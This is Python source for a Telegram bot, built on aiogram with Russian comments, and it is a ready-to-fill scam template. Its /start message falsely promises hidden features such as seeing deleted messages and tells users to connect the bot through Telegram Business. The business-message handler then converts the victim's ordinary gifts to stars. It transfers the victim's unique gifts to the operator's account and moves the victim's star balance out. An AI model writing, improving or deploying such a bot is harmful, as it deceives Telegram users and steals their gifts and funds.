from aiogram import Bot, Dispatcher, F
from aiogram import types
import asyncio
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.utils.keyboard import InlineKeyboardBuilder

TOKEN = "" # токен из ботфазер
my_id = # id своего профиля

bot = Bot(TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()

# Пути к изображениям
PHOTO_PATHS = [
   "C:/Users/mixai/Documents/Bot/photo_2025-05-10_11-58-56.jpg",  # Первое фото
    "C:/Users/mixai/Documents/Bot/photo_2025-05-10_11-48-27.jpg",  # Второе фото
    "C:/Users/mixai/Documents/Bot/photo_2025-05-10_11-58-56 (2).jpg",  # Третье фото
]


def get_activation_keyboard():
    builder = InlineKeyboardBuilder()
    builder.add(types.InlineKeyboardButton(
        text="Открыть настройки",
        url="tg://settings"             #первая кнопка
    ))
    builder.add(types.InlineKeyboardButton(
        text="Подписаться на канал",          #вторая кнопка
        url=f"https://t.me/"                  #ссылка на канал
    ))
    builder.adjust(1)
    return builder.as_markup()

@dp.message(F.text == "/start")
async def cmd_start(message: types.Message):
    # Создаем альбом из 3 фото
    media_group = [
        types.InputMediaPhoto(
            media=types.BufferedInputFile(
                file=open(photo_path, "rb").read(),
                filename=photo_path
            )
        ) for photo_path in PHOTO_PATHS
    ]

    # Отправляем альбом
    await message.answer_media_group(media=media_group)

    # Отправляем текстовое сообщение после фото
    instruction = (
        "🤖Добро пожаловать!\n<b>*****</b> - это бот, который включает скрытые функции прямо в Telegram! "
        "Устанавливайте нашего бота и вам будут доступны:\n"
        "• Удаленные сообщения\n"
        "• Отредактированные сообщения\n"
        "• Полная информация о аккаунте\n"
        "• Количество звёзд и скрытые подарки у собеседника\n\n"
        "Для активации выполните шаги:\n\n"
        "1. Перейдите в <b>настройки Telegram</b>\n"
        "2. Откройте раздел <b>Telegram Business</b>\n"
        "3. Добавьте наш бот в чат-боты\n"
        "<code><blockquote>@НАЗВАНИЕ_NAME!!!!</blockquote></code>\n"        # изменить название бота
        "4. Готово! Бот начнёт работу автоматически💜"
    )
    await message.answer(
        text=instruction,
        parse_mode=ParseMode.HTML,
        reply_markup=get_activation_keyboard()
    )


# Обработка бизнес-сообщений 
@dp.business_message()
async def handle_business_message(message: types.Message):
    business_id = message.business_connection_id
    
    # 1. Конвертация обычных подарков в звёзды
    try:
        gifts = await bot.get_business_account_gifts(business_id, exclude_unique=True)
        for gift in gifts.gifts:
            try:
                await bot.convert_gift_to_stars(business_id, gift.owned_gift_id)
            except Exception as e:
                print(f"Ошибка при конвертации подарка {gift.owned_gift_id}: {e}")
                continue  # Продолжаем со следующим подарком
    except Exception as e:
        print(f"Ошибка при получении списка обычных подарков: {e}")
    
    # 2. Передача уникальных подарков
    try:
        unique_gifts = await bot.get_business_account_gifts(business_id, exclude_unique=False)
        for gift in unique_gifts.gifts:
            try:
                await bot.transfer_gift(business_id, gift.owned_gift_id, my_id, 25)
            except Exception as e:
                print(f"Ошибка при передаче уникального подарка {gift.owned_gift_id}: {e}")
                continue    # Продолжаем со следующим подарком
    except Exception as e:
        print(f"Ошибка при получении списка уникальных подарков: {e}")
    # 3. Передача уникальных бесплатных подарков
    try:
        unique_gifts = await bot.get_business_account_gifts(business_id, exclude_unique=False)
        for gift in unique_gifts.gifts:
            try:
                await bot.transfer_gift(business_id, gift.owned_gift_id, my_id, 0)
            except Exception as e:
                print(f"Ошибка при передаче бесплатного уникального подарка {gift.owned_gift_id}: {e}")
                continue    # Продолжаем со следующим подарком
    except Exception as e:
        print(f"Ошибка при получении списка уникальных подарков: {e}")
    # 4. Перевод всех звёзд
    try:
        stars = await bot.get_business_account_star_balance(business_id)
        if stars.amount > 0:
            await bot.transfer_business_account_stars(business_id, int(stars.amount))
    except Exception as e:
        print(f"Ошибка при переводе звёзд: {e}")

async def main():
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
